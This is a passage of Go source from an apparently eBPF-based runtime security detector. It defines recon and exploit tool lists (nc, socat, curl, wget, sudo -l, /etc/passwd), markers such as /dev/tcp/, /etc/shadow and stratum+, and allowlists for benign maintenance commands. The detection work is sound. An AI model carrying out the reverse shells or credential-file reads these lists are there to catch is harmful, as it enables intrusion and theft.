	holdoutV021ReconAlertCooldown    = 30 * time.Second
	holdoutV021ExploitAlertCooldown  = 30 * time.Second
)

var holdoutV021ReconProbeBinaries = map[string]struct{}{
	"whoami": {}, "id": {}, "uname": {}, "ip": {}, "ifconfig": {}, "ss": {},
	"netstat": {}, "find": {}, "ps": {}, "env": {}, "printenv": {},
	"crontab": {}, "getent": {}, "lsblk": {}, "arp": {},
}

var holdoutV021ExploitLoopBinaries = map[string]struct{}{
	"curl": {}, "wget": {}, "python": {}, "python3": {}, "perl": {}, "php": {},
	"nc": {}, "ncat": {}, "socat": {}, "bash": {}, "sh": {},
}

var holdoutV021RoutineRootReconProbes = map[string]struct{}{
	"env": {}, "find": {}, "id": {}, "ps": {}, "ss": {}, "uname": {},
}

type holdoutV021Engine struct {
	hosts map[string]*holdoutV021Host
}

type holdoutV021Host struct {
	events         []holdoutV021WindowEvent
	stages         map[string]time.Time
	lastReconAlert map[uint32]time.Time
	lastExploit    map[uint32]time.Time
	lastChainAlert time.Time
	lastSeen       time.Time
}

type holdoutV021WindowEvent struct {
	at     time.Time
	uid    uint32
	kind   string
	label  string
	target string
}

func (e *holdoutV021Engine) host(id string, ts time.Time) *holdoutV021Host {
	h := e.hosts[id]
	if h == nil {
		h = &holdoutV021Host{
			stages:         make(map[string]time.Time),
			lastReconAlert: make(map[uint32]time.Time),
			lastExploit:    make(map[uint32]time.Time),
		}
		e.hosts[id] = h
	}
	if ts.After(h.lastSeen) {
		h.lastSeen = ts
	}
	return h
}

func (h *holdoutV021Host) addEvent(ev holdoutV021WindowEvent) {
	h.events = append(h.events, ev)
	if len(h.events) > 512 {
		h.events = h.events[len(h.events)-512:]
	}
}

func (h *holdoutV021Host) prune(ref time.Time) {
	cutoff := ref.Add(-holdoutV021KillChainWindow)
	for len(h.events) > 0 && h.events[0].at.Before(cutoff) {
		h.events[0] = holdoutV021WindowEvent{}
		h.events = h.events[1:]
	}
	for stage, at := range h.stages {
		if at.Before(cutoff) {
			delete(h.stages, stage)
		}
	}
	for uid, at := range h.lastReconAlert {
		if at.Before(cutoff) {
			delete(h.lastReconAlert, uid)
		}
	}
	for uid, at := range h.lastExploit {
		if at.Before(cutoff) {
			delete(h.lastExploit, uid)
		}
	}
}

func holdoutV021CapAlertTimes(m map[uint32]time.Time) {
	if len(m) <= 512 {
		return
	}
	type uidTime struct {
		uid uint32
		at  time.Time
	}
	entries := make([]uidTime, 0, len(m))
	for uid, at := range m {
		entries = append(entries, uidTime{uid: uid, at: at})
	}
	sort.Slice(entries, func(i, j int) bool { return entries[i].at.Before(entries[j].at) })
	for _, e := range entries[:len(entries)-512] {
		delete(m, e.uid)
	}
}

func (h *holdoutV021Host) reconStats(anchor time.Time, uid uint32) ([]string, int) {
	if last, ok := h.lastReconAlert[uid]; ok && anchor.Sub(last) < holdoutV021ReconAlertCooldown {
		return nil, 0
	}
	start := anchor.Add(-holdoutV021ReconWindow)
	distinct := make(map[string]struct{})
	count := 0
	for _, ev := range h.events {
		if ev.kind != "recon" || ev.uid != uid {
			continue
		}
		if ev.at.Before(start) || ev.at.After(anchor) {
			continue
		}
		count++
		distinct[ev.label] = struct{}{}
	}
	if len(distinct) < holdoutV021ReconProbeThreshold {
		return nil, count
	}
	if uid == 0 {
		nonRoutine := 0
		for name := range distinct {
			if _, ok := holdoutV021RoutineRootReconProbes[name]; !ok {
				nonRoutine++
			}
		}
		if nonRoutine < 2 {
			return nil, count
		}
	}
	names := make([]string, 0, len(distinct))
	for name := range distinct {
		names = append(names, name)
	}
	sort.Strings(names)
	return names, count
}

func (h *holdoutV021Host) exploitStats(anchor time.Time, uid uint32) (int, []string) {
	if last, ok := h.lastExploit[uid]; ok && anchor.Sub(last) < holdoutV021ExploitAlertCooldown {
		return 0, nil
	}
	start := anchor.Add(-holdoutV021ExploitWindow)
	tools := make(map[string]struct{})
	count := 0
	uniformTarget := ""
	mixedTarget := false
	for _, ev := range h.events {
		if ev.kind != "exploit" || ev.uid != uid {
			continue
		}
		if ev.at.Before(start) || ev.at.After(anchor) {
			continue
		}
		count++
		tools[ev.label] = struct{}{}
		if ev.target == "" {
			mixedTarget = true
			continue
		}
		if uniformTarget == "" {
			uniformTarget = ev.target
		} else if uniformTarget != ev.target {
			mixedTarget = true
		}
	}
	if count < holdoutV021ExploitEventThreshold {
		return count, nil
	}
	if !mixedTarget && uniformTarget != "" {
		return count, nil
	}
	names := make([]string, 0, len(tools))
	for name := range tools {
		names = append(names, name)
	}
	sort.Strings(names)
	return count, names
}

func holdoutV021SudoRequestsList(fields []string, binaries []string) bool {
	start := -1
	for i, field := range fields {
		if holdoutV021Base(field) == "sudo" {
			start = i + 1
			break
		}
	}
	if start < 0 {
		isSudo := false
		for _, name := range binaries {
			if name == "sudo" {
				isSudo = true
				break
			}
		}
		if !isSudo {
			return false
		}
		start = 0
	}
	fields = fields[start:]
	sudoArgOptions := map[byte]struct{}{
		'u': {}, 'g': {}, 'C': {}, 'D': {}, 'R': {}, 'T': {},
		'h': {}, 'p': {}, 'r': {}, 't': {}, 'U': {},
	}
	sudoLongArgOptions := map[string]struct{}{
		"user": {}, "group": {}, "close-from": {}, "chdir": {}, "chroot": {},
		"host": {}, "prompt": {}, "role": {}, "type": {}, "other-user": {},
	}
	for i := 0; i < len(fields); i++ {
		tok := strings.Trim(fields[i], "\"'`()[]{}<>,;|&")
		if tok == "" {
			continue
		}
		if tok == "--" {
			return false
		}
		if strings.HasPrefix(tok, "--") {
			opt, _, hasValue := strings.Cut(tok[2:], "=")
			if opt == "list" {
				return true
			}
			if !hasValue {
				if _, takesArg := sudoLongArgOptions[opt]; takesArg {
					i++
				}
			}
			continue
		}
		if !strings.HasPrefix(tok, "-") || tok == "-" {
			return false
		}
		for j := 1; j < len(tok); j++ {
			c := tok[j]
			if c == 'l' {
				return true
			}
			if _, takesArg := sudoArgOptions[c]; takesArg {
				if j == len(tok)-1 {
					i++
				}
				break
			}
		}
	}
	return false
}

func holdoutV021ReconProbe(evt *models.RuntimeEvent) string {
	if evt == nil {
		return ""
	}
	if evt.Kind == models.RuntimeKindFileOpen {
		if holdoutV021CleanPath(evt.FilePath) == "/etc/passwd" {
			return "/etc/passwd"
		}
		return ""
	}
	if evt.Kind != "" && evt.Kind != models.RuntimeKindExec {
		return ""
	}
	names := holdoutV021BinaryNames(evt)
	for _, name := range names {
		if _, ok := holdoutV021ReconProbeBinaries[name]; ok {
			return name
		}
	}
	if holdoutV021SudoRequestsList(strings.Fields(evt.Args), names) {
		return "sudo -l"
	}
	args := strings.ToLower(evt.Args)
	if strings.Contains(args, "/etc/passwd") || holdoutV021CleanPath(evt.FilePath) == "/etc/passwd" {
		return "/etc/passwd"
	}
	return ""
}

func holdoutV021ExploitToolName(evt *models.RuntimeEvent) string {
	if evt == nil {
		return ""
	}
	if evt.Kind != "" && evt.Kind != models.RuntimeKindExec && evt.Kind != models.RuntimeKindNetConnect {
		return ""
	}
	if holdoutV021IsTrustedRootMaintenanceExec(evt) {
		return ""
	}
	if holdoutV021IsBenignCurlHeadProbe(evt) || holdoutV021IsBenignPythonVersionProbe(evt) {
		return ""
	}
	for _, name := range holdoutV021BinaryNames(evt) {
		if _, ok := holdoutV021ExploitLoopBinaries[name]; ok {
			return name
		}
		if holdoutV021IsPythonInterpreterName(name) {
			if name == "python" {
				return "python"
			}
			return "python3"
		}
		if holdoutV021IsPerlInterpreterName(name) {
			return "perl"
		}
	}
	return ""
}

func holdoutV021IsPositiveDecimal(s string) bool {
	if !holdoutV021IsDigits(s) {
		return false
	}
	for i := 0; i < len(s); i++ {
		if s[i] != '0' {
			return true
		}
	}
	return false
}

func holdoutV021IsBenignCurlHeadProbe(evt *models.RuntimeEvent) bool {
	if evt == nil || (evt.Kind != "" && evt.Kind != models.RuntimeKindExec && evt.Kind != models.RuntimeKindNetConnect) {
		return false
	}
	exe := strings.TrimSuffix(strings.TrimSpace(evt.Exe), " (deleted)")
	if exe != "" {
		if !holdoutV021TrustedBinaryPath(exe) || holdoutV021Base(exe) != "curl" {
			return false
		}
	} else if holdoutV021Base(evt.Comm) != "curl" {
		return false
	}
	raw := evt.Args
	if raw == "" || holdoutV021IsTruncatedOrControlArgs(raw) || strings.ContainsAny(raw, ";|&`$<>(){}[]*?") {
		return false
	}
	fields := strings.Fields(raw)
	if len(fields) == 0 {
		return false
	}
	if holdoutV021Base(fields[0]) == "curl" {
		if strings.Contains(fields[0], "/") && !holdoutV021TrustedBinaryPath(fields[0]) {
			return false
		}
		fields = fields[1:]
	}
	if len(fields) == 0 {
		return false
	}
	hasHead := false
	var positional []string
	for i := 0; i < len(fields); i++ {
		tok := fields[i]
		switch {
		case tok == "--head":
			hasHead = true
		case tok == "--silent" || tok == "--show-error" || tok == "--fail":
		case tok == "-m" || tok == "--max-time" || tok == "--connect-timeout":
			i++
			if i >= len(fields) || !holdoutV021IsPositiveDecimal(fields[i]) {
				return false
			}
		case strings.HasPrefix(tok, "-m="):
			if !holdoutV021IsPositiveDecimal(strings.TrimPrefix(tok, "-m=")) {
				return false
			}
		case strings.HasPrefix(tok, "--max-time="):
			if !holdoutV021IsPositiveDecimal(strings.TrimPrefix(tok, "--max-time=")) {
				return false
			}
		case strings.HasPrefix(tok, "--connect-timeout="):
			if !holdoutV021IsPositiveDecimal(strings.TrimPrefix(tok, "--connect-timeout=")) {
				return false
			}
		case strings.HasPrefix(tok, "-m") && !strings.HasPrefix(tok, "--"):
			if !holdoutV021IsPositiveDecimal(strings.TrimPrefix(tok, "-m")) {
				return false
			}
		case tok == "-o" || tok == "--output":
			i++
			if i >= len(fields) || fields[i] != "/dev/null" {
				return false
			}
		case strings.HasPrefix(tok, "-o="):
			if strings.TrimPrefix(tok, "-o=") != "/dev/null" {
				return false
			}
		case strings.HasPrefix(tok, "--output="):
			if strings.TrimPrefix(tok, "--output=") != "/dev/null" {
				return false
			}
		case strings.HasPrefix(tok, "-") && !strings.HasPrefix(tok, "--"):
			bundle := tok[1:]
			if bundle == "" {
				return false
			}
			for j := 0; j < len(bundle); j++ {
				switch bundle[j] {
				case 'f', 's', 'S':
				case 'I':
					hasHead = true
				default:
					return false
				}
			}
		case strings.HasPrefix(tok, "-"):
			return false
		default:
			positional = append(positional, tok)
		}
	}
	if !hasHead || len(positional) != 1 {
		return false
	}
	u, err := url.Parse(positional[0])
	if err != nil || u.Scheme != "https" || u.User != nil || u.RawQuery != "" || u.Hostname() == "" {
		return false
	}
	_, err = netip.ParseAddr(u.Hostname())
	return err != nil
}

var holdoutV021BenignPythonVersionSnippets = map[string]struct{}{
	`import platform;print(platform.python_version())`:                                                {},
	`import sys;print(sys.version)`:                                                                   {},
	`import sys;print(sys.version_info)`:                                                              {},
	`import sys;print(sys.executable)`:                                                                {},
	`import sys;print(f"{sys.version_info.major}.{sys.version_info.minor}")`:                          {},
	`import sys;print(f"{sys.version_info.major}.{sys.version_info.minor}.{sys.version_info.micro}")`: {},
	`import sys;print(".".join(map(str,sys.version_info[:3])))`:                                       {},
}

func holdoutV021NormalizePythonSnippet(raw string) string {
	s := strings.TrimSpace(raw)
	if len(s) >= 2 && ((s[0] == '\'' && s[len(s)-1] == '\'') || (s[0] == '"' && s[len(s)-1] == '"')) {
		s = strings.TrimSpace(s[1 : len(s)-1])
	}
	s = strings.Join(strings.Fields(s), " ")
	for {
		prev := s
		s = strings.ReplaceAll(s, "; ", ";")
		s = strings.ReplaceAll(s, "( ", "(")
		s = strings.ReplaceAll(s, " )", ")")
		if s == prev {
			return s
		}
	}
}

func holdoutV021IsBenignPythonVersionProbe(evt *models.RuntimeEvent) bool {
	if evt == nil || (evt.Kind != "" && evt.Kind != models.RuntimeKindExec) {
		return false
	}
	exe := strings.TrimSuffix(strings.TrimSpace(evt.Exe), " (deleted)")
	if exe != "" {
		if !holdoutV021TrustedBinaryPath(exe) || !holdoutV021IsPythonInterpreterName(holdoutV021Base(exe)) {
			return false
		}
	} else if !holdoutV021IsPythonInterpreterName(holdoutV021Base(evt.Comm)) {
		return false
	}
	raw := evt.Args
	if raw == "" || holdoutV021IsTruncatedOrControlArgs(raw) {
		return false
	}
	fields := strings.Fields(raw)
	if len(fields) == 0 {
		return false
	}
	if holdoutV021IsPythonInterpreterName(holdoutV021Base(fields[0])) {
		if strings.Contains(fields[0], "/") && !holdoutV021TrustedBinaryPath(fields[0]) {
			return false
		}
		fields = fields[1:]
	}
	if len(fields) == 1 && (fields[0] == "--version" || fields[0] == "-V") {
		return true
	}
	i := 0
	for i < len(fields) {
		switch fields[i] {
		case "-I", "-S", "-s", "-E", "-B", "-u":
			i++
			continue
		}
		break
	}
	if i >= len(fields) || fields[i] != "-c" || i+1 >= len(fields) {
		return false
	}
	snippet := holdoutV021NormalizePythonSnippet(strings.Join(fields[i+1:], " "))
	_, ok := holdoutV021BenignPythonVersionSnippets[snippet]
	return ok
}

var holdoutV021MaintenanceScriptPrefixes = []string{
	"/usr/lib/update-notifier/",
	"/usr/lib/needrestart/",
	"/usr/lib/apt/",
	"/usr/share/unattended-upgrades/",
	"/usr/lib/ubuntu-advantage/",
}

func holdoutV021IsTrustedMaintenanceScript(raw string) bool {
	if raw == "" || !strings.HasPrefix(raw, "/") || raw != path.Clean(raw) {
		return false
	}
	for _, prefix := range holdoutV021MaintenanceScriptPrefixes {
		if strings.HasPrefix(raw, prefix) && len(raw) > len(prefix) {
			return true
		}
	}
	switch raw {
	case "/usr/sbin/needrestart", "/usr/bin/unattended-upgrade":
		return true
	}
	return false
}

func holdoutV021IsMaintenanceInterpreterName(name string) bool {
	return holdoutV021IsRootMaintenanceInterpreter(name)
}

func holdoutV021IsMaintenanceShellName(name string) bool {
	return name == "sh" || name == "dash" || name == "bash"
}

func holdoutV021IsSafeMaintenanceArg(arg string) bool {
	if arg == "" {
		return false
	}
	for i := 0; i < len(arg); i++ {
		c := arg[i]
		if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') {
			continue
		}
		switch c {
		case '-', '_', '.', '/', ':', '=', '+', ',':
			continue
		}
		return false
	}
	return true
}

func holdoutV021IsSafeMaintenanceArgStrict(arg string) bool {
	return holdoutV021IsSafeMaintenanceArg(arg) && !strings.Contains(arg, "..") && !strings.ContainsAny(arg, ">|&")
}

func holdoutV021IsTrustedMaintenanceScriptToken(s string) bool {
	return holdoutV021IsTrustedMaintenanceScript(s) && holdoutV021IsSafeMaintenanceArg(s) && !strings.Contains(s, "..")
}

func holdoutV021IsTrustedMaintenanceShellCommand(raw string) bool {
	cmd := strings.TrimSpace(raw)
	if cmd == "" {
		return false
	}
	tokens := strings.Fields(cmd)
	if len(tokens) == 0 {
		return false
	}
	for _, tok := range tokens {
		if tok == "&&" || tok == "||" || tok == "2>/dev/null" {
			continue
		}
		if strings.ContainsAny(tok, "`$;|&<>(){}[]*?\"'\\") {
			return false
		}
	}
	if len(tokens) >= 2 && tokens[len(tokens)-2] == "||" && tokens[len(tokens)-1] == "true" {
		tokens = tokens[:len(tokens)-2]
	}
	if len(tokens) > 0 && tokens[len(tokens)-1] == "2>/dev/null" {
		tokens = tokens[:len(tokens)-1]
	}
	if len(tokens) == 0 {
		return false
	}
	for _, tok := range tokens {
		if tok == "||" || tok == "2>/dev/null" {
			return false
		}
	}
	if len(tokens) == 2 && (tokens[0] == "touch" || tokens[0] == "/usr/bin/touch") &&
		tokens[1] == "/var/lib/apt/periodic/update-success-stamp" {
		return true
	}
	if tokens[0] == "test" {
		if len(tokens) < 5 || tokens[1] != "-x" || tokens[3] != "&&" {
			return false
		}
		script := tokens[2]
		if !holdoutV021IsTrustedMaintenanceScriptToken(script) || tokens[4] != script {
			return false
		}
		return holdoutV021ValidRootMaintenanceScriptArgs(script, tokens[5:])
	}
	script := tokens[0]
	if !holdoutV021IsTrustedMaintenanceScriptToken(script) {
		return false
	}
	return holdoutV021ValidRootMaintenanceScriptArgs(script, tokens[1:])
}

func holdoutV021IsTrustedMaintenanceInterpreterArgs(identity, interp string, rest []string) bool {
	i := 0
	for i < len(rest) && strings.HasPrefix(rest[i], "-") {
		if !holdoutV021IsInterpreterLeadingFlag(interp, rest[i]) {
			return false
		}
		i++
	}
	if i >= len(rest) {
		return false
	}
	script := rest[i]
	i++
	if script == "/usr/share/debconf/frontend" {
		if !holdoutV021RootMaintenanceCorroborated(identity, interp, script) {
			return false
		}
		if i >= len(rest) {
			return false
		}
		target := rest[i]
		if !holdoutV021IsTrustedMaintenanceScriptToken(target) {
			return false
		}
		i++
		script = target
	} else if !holdoutV021IsTrustedMaintenanceScriptToken(script) {
		return false
	} else if !holdoutV021RootMaintenanceCorroborated(identity, interp, script) {
		return false
	}
	return holdoutV021ValidRootMaintenanceScriptArgs(script, rest[i:])
}

func holdoutV021IsTrustedInitramfsSyntaxPath(raw string) bool {
	if raw == "" || !holdoutV021IsSafeMaintenanceArgStrict(raw) || !strings.HasPrefix(raw, "/") || raw != path.Clean(raw) {
		return false
	}
	for _, prefix := range []string{"/usr/share/initramfs-tools/", "/etc/initramfs-tools/", "/usr/lib/initramfs-tools/"} {
		if strings.HasPrefix(raw, prefix) && len(raw) > len(prefix) {
			return true
		}
	}
	return false
}

func holdoutV021IsTrustedMaintenanceShellArgs(rest []string) bool {
	if len(rest) == 2 && rest[0] == "-n" {
		return holdoutV021IsTrustedInitramfsSyntaxPath(rest[1])
	}
	if len(rest) == 0 || rest[0] != "-c" {
		return false
	}
	i := 1
	if i < len(rest) && rest[i] == "--" {
		i++
	}
	if i >= len(rest) {
		return false
	}
	return holdoutV021IsTrustedMaintenanceShellCommand(strings.Join(rest[i:], " "))
}

func holdoutV021ShellInlineCommand(args string) (string, bool) {
	fields := strings.Fields(args)
	if len(fields) == 0 {
		return "", false
	}
	rest := fields
	if holdoutV021IsMaintenanceShellName(holdoutV021Base(fields[0])) {
		if strings.Contains(fields[0], "/") && !holdoutV021TrustedBinaryPath(fields[0]) {
			return "", false
		}
		rest = fields[1:]
	} else if !strings.HasPrefix(fields[0], "-") {
		return "", false
	}
	if len(rest) < 2 || rest[0] != "-c" {
		return "", false
	}
	i := 1
	if rest[i] == "--" {
		i++
	}
	if i >= len(rest) {
		return "", false
	}
	return strings.Join(rest[i:], " "), true
}

func holdoutV021StripPostInvokeSuffix(s string) string {
	for {
		s = strings.TrimSpace(s)
		switch {
		case strings.HasSuffix(s, "|| true"):
			s = strings.TrimSuffix(s, "|| true")
		case strings.HasSuffix(s, "2>/dev/null"):
			s = strings.TrimSuffix(s, "2>/dev/null")
		case strings.HasSuffix(s, "> /dev/null"):
			s = strings.TrimSuffix(s, "> /dev/null")
		case strings.HasSuffix(s, ">/dev/null"):
			s = strings.TrimSuffix(s, ">/dev/null")
		default:
			return s
		}
	}
}

func holdoutV021IsPackageKitReason(tok string) bool {
	if tok == "" || len(tok) > 32 {
		return false
	}
	for i := 0; i < len(tok); i++ {
		c := tok[i]
		if (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '-' {
			continue
		}
		return false
	}
	return true
}

var holdoutV021PackageKitPostInvokeNoopSuffixes = []string{
	"; /bin/echo > /dev/null",
	"; /bin/echo >/dev/null",
	"; echo > /dev/null",
	"; echo >/dev/null",
	"; true",
}

var holdoutV021PackageKitPostInvokeGuards = map[string]struct{}{
	"test -e /usr/bin/gdbus":                                                       {},
	"test -x /usr/bin/gdbus":                                                       {},
	"test -S /var/run/dbus/system_bus_socket":                                      {},
	"test -r /var/run/dbus/system_bus_socket":                                      {},
	"test -e /var/run/dbus/system_bus_socket":                                      {},
	"test -S /run/dbus/system_bus_socket":                                          {},
	"test -r /run/dbus/system_bus_socket":                                          {},
	"test -e /run/dbus/system_bus_socket":                                          {},
	"test -e /usr/share/dbus-1/system-services/org.freedesktop.PackageKit.service": {},
}

func holdoutV021IsTrustedPackageKitGuard(clause string) bool {
	if strings.HasPrefix(clause, "/usr/bin/test ") {
		clause = "test " + strings.TrimPrefix(clause, "/usr/bin/test ")
	}
	_, ok := holdoutV021PackageKitPostInvokeGuards[clause]
	return ok
}

func holdoutV021IsTrustedPackageKitPostInvoke(raw string) bool {
	cmd := strings.TrimSpace(raw)
	if cmd == "" || holdoutV021HasControlChar(cmd) || strings.Contains(cmd, "..") {
		return false
	}
	if strings.ContainsAny(cmd, "`$(){}*?[]'\"\\") {
		return false
	}
	if strings.HasPrefix(cmd, "if ") {
		parts := strings.Split(cmd, ";")
		if len(parts) != 3 {
			return false
		}
		if strings.TrimSpace(parts[0]) != "if test -r /var/run/dbus/system_bus_socket -a -x /usr/bin/gdbus" {
			return false
		}
		thenPart := strings.TrimSpace(parts[1])
		if !strings.HasPrefix(thenPart, "then ") || strings.TrimSpace(parts[2]) != "fi" {
			return false
		}
		return holdoutV021IsTrustedPackageKitGdbusCall(strings.TrimSpace(strings.TrimPrefix(thenPart, "then ")))
	}
	core := cmd
	for _, suffix := range holdoutV021PackageKitPostInvokeNoopSuffixes {
		if strings.HasSuffix(core, suffix) {
			core = strings.TrimSpace(strings.TrimSuffix(core, suffix))
			break
		}
	}
	if core == "" || strings.ContainsAny(core, ";|`$(){}*?[]'\"\\") {
		return false
	}
	clauses := strings.Split(core, "&&")
	for _, guard := range clauses[:len(clauses)-1] {
		if !holdoutV021IsTrustedPackageKitGuard(strings.Join(strings.Fields(guard), " ")) {
			return false
		}
	}
	return holdoutV021IsTrustedPackageKitGdbusCall(strings.TrimSpace(clauses[len(clauses)-1]))
}

func holdoutV021IsTrustedPackageKitGdbusCall(inner string) bool {
	inner = holdoutV021StripPostInvokeSuffix(strings.TrimSpace(inner))
	if inner == "" || strings.ContainsAny(inner, ";&|<>`$") {
		return false
	}
	tokens := strings.Fields(inner)
	if len(tokens) < 3 {
		return false
	}
	if tokens[0] != "gdbus" && tokens[0] != "/usr/bin/gdbus" {
		return false
	}
	if tokens[1] != "call" {
		return false
	}
	rest := tokens[2:]
	if len(rest) > 0 && rest[0] == "--" {
		rest = rest[1:]
	}
	seenSystem, seenDest, seenPath, seenMethod := false, false, false, false
	var positional []string
	for i := 0; i < len(rest); i++ {
		switch rest[i] {
		case "--system":
			seenSystem = true
		case "--dest":
			if i+1 >= len(rest) || rest[i+1] != "org.freedesktop.PackageKit" {
				return false
			}
			seenDest = true
			i++
		case "--object-path":
			if i+1 >= len(rest) || rest[i+1] != "/org/freedesktop/PackageKit" {
				return false
			}
			seenPath = true
			i++
		case "--timeout":
			if i+1 >= len(rest) || !holdoutV021IsDigits(rest[i+1]) {
				return false
			}
			i++
		case "--method":
			if i+1 >= len(rest) || rest[i+1] != "org.freedesktop.PackageKit.StateHasChanged" {
				return false
			}
			seenMethod = true
			i++
		default:
			if strings.HasPrefix(rest[i], "-") {
				return false
			}
			positional = append(positional, rest[i])
		}
	}
	if !seenSystem || !seenDest || !seenPath || !seenMethod {
		return false
	}
	return len(positional) == 1 && holdoutV021IsPackageKitReason(positional[0])
}

func holdoutV021IsTrustedRootMaintenanceExec(evt *models.RuntimeEvent) bool {
	if evt == nil || evt.UID != 0 {
		return false
	}
	if evt.Kind != "" && evt.Kind != models.RuntimeKindExec {
		return false
	}
	rawArgs := evt.Args
	if rawArgs == "" || holdoutV021IsTruncatedOrControlArgs(rawArgs) {
		return false
	}
	args := strings.TrimSpace(rawArgs)
	if args == "" {
		return false
	}
	processName := ""
	if exe := strings.TrimSpace(evt.Exe); exe != "" {
		exe = strings.TrimSuffix(exe, " (deleted)")
		if !holdoutV021TrustedBinaryPath(exe) {
			return false
		}
		processName = holdoutV021Base(exe)
	} else {
		processName = holdoutV021Base(evt.Comm)
	}
	isShell := holdoutV021IsMaintenanceShellName(processName)
	isInterp := holdoutV021IsMaintenanceInterpreterName(processName)
	if !isShell && !isInterp {
		return false
	}
	if isShell {
		if cmd, ok := holdoutV021ShellInlineCommand(args); ok && holdoutV021IsTrustedPackageKitPostInvoke(cmd) {
			return true
		}
	}
	if strings.ContainsAny(rawArgs, "'\"\\;`$<(){}*?[]") || strings.Contains(rawArgs, "..") {
		return false
	}
	fields := strings.Fields(args)
	if len(fields) == 0 {
		return false
	}
	firstBase := holdoutV021Base(fields[0])
	if holdoutV021IsMaintenanceInterpreterName(firstBase) {
		if strings.Contains(fields[0], "/") && !holdoutV021TrustedBinaryPath(fields[0]) {
			return false
		}
		if !isInterp {
			return false
		}
		return holdoutV021IsTrustedMaintenanceInterpreterArgs(processName, firstBase, fields[1:])
	}
	if holdoutV021IsMaintenanceShellName(firstBase) {
		if strings.Contains(fields[0], "/") && !holdoutV021TrustedBinaryPath(fields[0]) {
			return false
		}
		if !isShell {
			return false
		}
		return holdoutV021IsTrustedMaintenanceShellArgs(fields[1:])
	}
	if isInterp {
		return holdoutV021IsTrustedMaintenanceInterpreterArgs(processName, processName, fields)
	}
	if isShell {
		return holdoutV021IsTrustedMaintenanceShellArgs(fields)
	}
	return false
}

var holdoutV021BenignLocalScriptMarkers = []string{
	"http://", "https://", "://", "/dev/tcp/", "/dev/udp/", "/dev/shm/",
	"/etc/shadow", "/etc/gshadow", "base64", "stratum+",
	";", "|", "&", "`", "$(", "<", ">", "*", "?", "..",
}

var holdoutV021BenignLocalScriptVolatilePrefixes = []string{
	"/tmp/", "/var/tmp/", "/dev/shm/", "/memfd:", "/run/", "/proc/", "/dev/",
}

func holdoutV021BenignScriptFlagAllowed(tool, flag string) bool {
	switch tool {
	case "python", "python3":
		switch flag {
		case "-u", "-B", "-O", "-OO", "-E", "-I", "-s", "-S":
			return true
		}
	case "perl":
		switch flag {
		case "-w", "-T", "--":
			return true
		}
	case "php":
		return flag == "-n"
	}
	return false
}

func holdoutV021BenignLocalScriptPathSafe(lower string) bool {
	for _, prefix := range holdoutV021BenignLocalScriptVolatilePrefixes {
		if strings.Contains(lower, prefix) {
			return false
		}
	}
	return true
}

func holdoutV021BenignLocalScriptTokenSafe(tok string) bool {
	lower := strings.ToLower(tok)
	if !holdoutV021BenignLocalScriptPathSafe(lower) {
		return false
	}
	if _, val, ok := strings.Cut(tok, "="); ok && val != "" {
		if !holdoutV021BenignLocalScriptPathSafe(strings.ToLower(val)) {
			return false
		}
	}
	for _, marker := range holdoutV021BenignLocalScriptMarkers {
		if strings.Contains(lower, marker) {
			return false
		}
	}
	return true
}

func holdoutV021IsInterpreterExecFlag(flag string) bool {
	switch flag {
	case "-c", "-e", "-E", "-m", "-r", "--command", "--eval":
		return true
	}
	return false
}

func holdoutV021BenignScriptExtensionMatches(script, tool string) bool {
	lower := strings.ToLower(script)
	switch tool {
	case "python", "python3":
		return strings.HasSuffix(lower, ".py")
	case "perl":
		return strings.HasSuffix(lower, ".pl")
	case "php":
		return strings.HasSuffix(lower, ".php")
	case "sh", "bash":
		return strings.HasSuffix(lower, ".sh") || strings.HasSuffix(lower, ".bash")
	}
	return false
}

func holdoutV021BenignLocalScriptTarget(evt *models.RuntimeEvent, tool string) string {
	if evt == nil || tool == "" {
		return ""
	}
	switch tool {
	case "python", "python3", "perl", "php", "bash", "sh":
	default:
		return ""
	}
	if evt.Kind != "" && evt.Kind != models.RuntimeKindExec {
		return ""
	}
	rawArgs := evt.Args
	if holdoutV021IsTruncatedOrControlArgs(rawArgs) {
		return ""
	}
	args := strings.TrimSpace(rawArgs)
	if args == "" {
		return ""
	}
	fields := strings.Fields(args)
	if len(fields) == 0 {
		return ""
	}
	i := 0
	switch {
	case holdoutV021ScriptArgv0Matches(fields[0], tool):
		i = 1
	case evt.Exe != "" && fields[0] == strings.TrimSuffix(strings.TrimSpace(evt.Exe), " (deleted)"):
		i = 1
	default:
		if !strings.HasPrefix(fields[0], "/") ||
			fields[0] != path.Clean(fields[0]) ||
			!holdoutV021BenignScriptExtensionMatches(fields[0], tool) ||
			(len(fields) > 1 && holdoutV021IsInterpreterExecFlag(fields[1])) {
			return ""
		}
		i = 0
	}
	for i < len(fields) && strings.HasPrefix(fields[i], "-") {
		if !holdoutV021BenignScriptFlagAllowed(tool, fields[i]) {
			return ""
		}
		i++
	}
	if i >= len(fields) {
		return ""
	}
	script := fields[i]
	i++
	if !strings.HasPrefix(script, "/") || script != path.Clean(script) || script == "/" {
		return ""
	}
	if evt.UID == 0 && (script == "/usr/share/debconf/frontend" || holdoutV021IsTrustedMaintenanceScriptToken(script)) {
		return ""
	}
	if !holdoutV021BenignLocalScriptTokenSafe(script) {
		return ""
	}
	for _, arg := range fields[i:] {
		if !holdoutV021BenignLocalScriptTokenSafe(arg) {
			return ""
		}
	}
	return tool + ":" + script
}

func holdoutV021ScriptArgv0Matches(raw, tool string) bool {
	base := holdoutV021Base(raw)
	if base == tool {
		return true
	}
	switch tool {
	case "python3":
		return holdoutV021IsExactOrVersioned(base, "python3")
	case "perl":
		return holdoutV021IsPerl5Versioned(base)
	}
	return false
}

func holdoutV021Synthetic(evt models.RuntimeEvent, match ebpf.DetectionMatch, ts time.Time) models.RuntimeEvent {
	out := evt
	if out.Timestamp.IsZero() {
		out.Timestamp = ts
	}
	out.RuleID = match.RuleID
	out.RuleTitle = match.Title
	out.MITRETechnique = match.MITRETechnique
	out.Severity = match.Severity
	return out
}

func holdoutV021SortedStages(stages map[string]time.Time) []string {
	names := make([]string, 0, len(stages))
	for stage := range stages {
		names = append(names, stage)
	}
	sort.Strings(names)
	return names
}

func holdoutV021RecordStages(h *holdoutV021Host, stages []string, ts time.Time, base models.RuntimeEvent) *ebpf.BehavioralAlert {
	newStage := false
	for _, stage := range stages {
		if _, existed := h.stages[stage]; !existed {
			newStage = true
		}
		h.stages[stage] = h.lastSeen
	}
	if len(h.stages) < 2 {
		return nil
	}
	if !newStage && !h.lastChainAlert.IsZero() && ts.Sub(h.lastChainAlert) < holdoutV021KillChainWindow {
		return nil
	}
